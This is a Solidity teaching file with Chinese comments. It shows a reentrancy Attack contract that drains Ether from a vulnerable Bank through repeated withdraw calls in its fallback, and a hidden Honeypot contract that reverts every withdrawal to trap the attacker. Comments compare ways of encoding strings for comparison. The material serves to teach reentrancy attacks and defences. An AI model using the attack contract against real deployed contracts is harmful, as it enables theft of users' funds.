// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

import "./Vulnerable.sol";

// 黑客尝试通过重入漏洞转出存储在Bank中的Ether

contract Attack {
    Bank bank;

    constructor(Bank _bank) {
        bank = _bank;
    }

    fallback() external payable {
        if (address(bank).balance >= 1 ether) {
            bank.withdraw(1 ether);
        }
    }

    function attack() public payable {
        bank.deposit{value: 1 ether}();
        bank.withdraw(1 ether);
    }

    function getBalance() public view returns(uint256) {
        return address(this).balance;
    }
}

// 假设下面这段代码单独存放在别的的文件中，其他人都无法查看

contract Honeypot {
    event Log(address caller, uint256 amount, string action);

    function log(address _caller, uint256 _amount, string memory _action)
        public 
    {   
        emit Log(_caller, _amount, _action);

        if (equal(_action, "Withdraw")) {
            revert("It's a trap");
        }
    }

// 用于比较字符串的函数，使用keccak256实现转换
/*3种字节转换的对比：
    编码方式        bytes("Hello")                      abi.encode("Hello")                      keccak256(abi.encodePacked("Hello"))
    总字节          64字节                              96字节                                    5字节
    实际结构        长度(32) + 数据(5) + 填充(27)        偏移(32) + 长度(32) + 数据+填充(32)        数据(5)
    gas消耗         贵                                  最贵                                      最便宜

    keccak256其实就是把上面的字节数据哈希成一个32字节的数据，它会把长度、偏移数据看作为0x00，但仍按照原有的字节长度去哈希，即使他们的数据都是相同的，
但因为字节长度不一样，所以最后哈希出来的结果都不一样

最后总结一下什么时候用什么？
    abi.encodePacked()：✅ 字符串比较、哈希计算、Gas敏感操作
        if (keccak256(abi.encodePacked(role)) == keccak256(abi.encodePacked("admin"))) {
            // 最省Gas的选择  
        }

    bytes()：✅ 需要操作字符串内容、社区标准、可读性优先
        bytes memory nameBytes = bytes(name);
        for (uint i = 0; i < nameBytes.length; i++) {
            // 遍历字符串字符
        }

    abi.encode()：✅ 跨合约调用、需要完整ABI编码、外部交互
        (bool success, bytes memory data) = otherContract.call(
            abi.encodeWithSignature("someFunc(string)", myString)
        );
*/
    function equal(string memory _a, string memory _b)
        public 
        pure 
        returns(bool)
    {
        return keccak256(abi.encodePacked(_a)) == keccak256(abi.encodePacked(_b));
    }
}

/* 上面这个蜜罐合约会阻止所有提现的行为，因为当执行到最后一步 logger.log时，实际会执行 Honeypot.log
    if (equal(_action, "Withdraw")) {
                revert("It's a trap");
            }
    这会导致之前所有的交易回滚，不管之前重入提现了多少次，最后黑客会退回所有的Ether，损失了gas费
但正常用户提现也会失败，所以这只是一个教学例子，正常情况应该会去判断这个用户是否为恶意用户，从而有
选择性的阻止提现，而不是像这个合约一样阻止所有提现
*/
